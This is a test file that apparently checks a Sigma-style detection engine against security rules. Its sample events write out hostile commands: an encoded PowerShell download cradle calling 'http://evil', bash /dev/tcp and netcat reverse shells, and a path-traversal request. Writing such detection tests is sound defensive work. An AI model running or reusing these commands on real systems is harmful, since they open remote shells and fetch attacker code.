///|
test "conformance: Windows PowerShell wide base64offset + windash" {
  let rule_yaml =
    #|title: PowerShell Encoded Download Cradle
    #|id: 9b3e1120-2c44-4c6f-a90b-001122334455
    #|level: critical
    #|tags:
    #|  - attack.execution
    #|  - attack.t1059.001
    #|logsource:
    #|  category: process_creation
    #|  product: windows
    #|detection:
    #|  selection_img:
    #|    Image|endswith:
    #|      - '\powershell.exe'
    #|      - '\pwsh.exe'
    #|  selection_flag:
    #|    CommandLine|windash|contains:
    #|      - ' -enc '
    #|      - ' -encodedcommand '
    #|  selection_payload:
    #|    EncodedPayload|wide|base64offset|contains:
    #|      - 'DownloadString'
    #|      - 'Invoke-Expression'
    #|  filter_benign:
    #|    ParentImage|endswith: '\sccm_agent.exe'
    #|  condition: selection_img and selection_flag and selection_payload and not filter_benign
  let rule = @moonsigma.parse_rule(rule_yaml)
  assert_eq(@moonsigma.validate_rule(rule).length(), 0)
  // Pad by 1 UTF-16 char so target lands at a shifted Base64 boundary
  let payload = @moonsigma.encode_base64(
    @moonsigma.encode_utf16le(
      "xIEX (New-Object Net.WebClient).DownloadString('http://evil')",
    ),
  )
  let ev_attack : Json = {
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "ParentImage": "C:\\Windows\\System32\\cmd.exe",
    "CommandLine": "powershell.exe /enc " + payload,
    "EncodedPayload": payload,
  }
  assert_true(@moonsigma.evaluate(rule, ev_attack))
  let ev_filtered : Json = {
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "ParentImage": "C:\\Program Files\\SCCM\\sccm_agent.exe",
    "CommandLine": "powershell.exe /enc " + payload,
    "EncodedPayload": payload,
  }
  assert_false(@moonsigma.evaluate(rule, ev_filtered))
}

///|
test "conformance: Linux reverse shell regex and all-match" {
  let rule_yaml =
    #|title: Linux Reverse Shell Attempt
    #|level: high
    #|logsource:
    #|  product: linux
    #|  category: process_creation
    #|detection:
    #|  sel_bash:
    #|    cmd|re: 'bash\s+-i\s+>&\s*/dev/tcp/\d{1,3}(\.\d{1,3}){3}/\d+'
    #|  sel_nc:
    #|    cmd|contains|all:
    #|      - 'nc '
    #|      - '-e /bin/'
    #|  condition: 1 of sel_*
  let rule = @moonsigma.parse_rule(rule_yaml)
  assert_eq(@moonsigma.validate_rule(rule).length(), 0)
  assert_true(
    @moonsigma.evaluate(rule, {
      "cmd": "bash -i >& /dev/tcp/198.51.100.4/4444 0>&1",
    }),
  )
  assert_true(
    @moonsigma.evaluate(rule, { "cmd": "nc 198.51.100.4 9001 -e /bin/sh" }),
  )
  assert_false(@moonsigma.evaluate(rule, { "cmd": "nc -zv 198.51.100.4 443" }))
}

///|
test "conformance: Network Firewall IPv4 and IPv6 CIDR exclusion" {
  let rule_yaml =
    #|title: Outbound Non-Private C2 Port
    #|level: medium
    #|logsource:
    #|  category: firewall
    #|detection:
    #|  sel_port:
    #|    dst_port:
    #|      - 4444
    #|      - 1337
    #|      - 8443
    #|  filter_private_v4:
    #|    dst_ip|cidr:
    #|      - '10.0.0.0/8'
    #|      - '172.16.0.0/12'
    #|      - '192.168.0.0/16'
    #|  filter_private_v6:
    #|    dst_ip|cidr:
    #|      - 'fe80::/10'
    #|      - '::1/128'
    #|      - 'fc00::/7'
    #|  condition: sel_port and not (filter_private_v4 or filter_private_v6)
  let rule = @moonsigma.parse_rule(rule_yaml)
  assert_eq(@moonsigma.validate_rule(rule).length(), 0)
  assert_true(
    @moonsigma.evaluate(rule, { "dst_ip": "203.0.113.5", "dst_port": 4444 }),
  )
  assert_false(
    @moonsigma.evaluate(rule, { "dst_ip": "10.20.30.40", "dst_port": 4444 }),
  )
  assert_false(
    @moonsigma.evaluate(rule, { "dst_ip": "fe80::1", "dst_port": 4444 }),
  )
  assert_true(
    @moonsigma.evaluate(rule, { "dst_ip": "2001:db8::99", "dst_port": 8443 }),
  )
}

///|
test "conformance: Kubernetes Audit secret access with nested fields" {
  let rule_yaml =
    #|title: K8s Bulk Secret Access
    #|level: high
    #|logsource:
    #|  product: kubernetes
    #|  service: audit
    #|detection:
    #|  sel_verb:
    #|    verb:
    #|      - get
    #|      - list
    #|    objectRef.resource: secrets
    #|  sel_scope:
    #|    objectRef.namespace|startswith: 'kube-'
    #|  filter_sys:
    #|    user.username|startswith: 'system:serviceaccount:kube-system:'
    #|  condition: sel_verb and sel_scope and not filter_sys
  let rule = @moonsigma.parse_rule(rule_yaml)
  assert_eq(@moonsigma.validate_rule(rule).length(), 0)
  assert_true(
    @moonsigma.evaluate(rule, {
      "verb": "list",
      "objectRef": { "resource": "secrets", "namespace": "kube-public" },
      "user": { "username": "dev-bob" },
    }),
  )
  assert_false(
    @moonsigma.evaluate(rule, {
      "verb": "list",
      "objectRef": { "resource": "secrets", "namespace": "kube-system" },
      "user": { "username": "system:serviceaccount:kube-system:controller" },
    }),
  )
}

///|
test "conformance: numeric thresholds and web access log anomalies" {
  let rule_yaml =
    #|title: Large 200 Exfiltration or SQLi Burst
    #|level: medium
    #|detection:
    #|  sel_exfil:
    #|    status: 200
    #|    bytes|gt: 100000
    #|    path|startswith: '/export/'
    #|  sel_probe:
    #|    status|gte: 400
    #|    status|lte: 503
    #|    path|contains:
    #|      - '../'
    #|      - '%2e%2e'
    #|  condition: sel_exfil or sel_probe
  let rule = @moonsigma.parse_rule(rule_yaml)
  assert_eq(@moonsigma.validate_rule(rule).length(), 0)
  assert_true(
    @moonsigma.evaluate(rule, {
      "status": 200,
      "bytes": 250000,
      "path": "/export/users.csv",
    }),
  )
  assert_false(
    @moonsigma.evaluate(rule, {
      "status": 200,
      "bytes": 500,
      "path": "/export/users.csv",
    }),
  )
  assert_true(
    @moonsigma.evaluate(rule, {
      "status": 404,
      "bytes": 120,
      "path": "/static/../etc/passwd",
    }),
  )
}
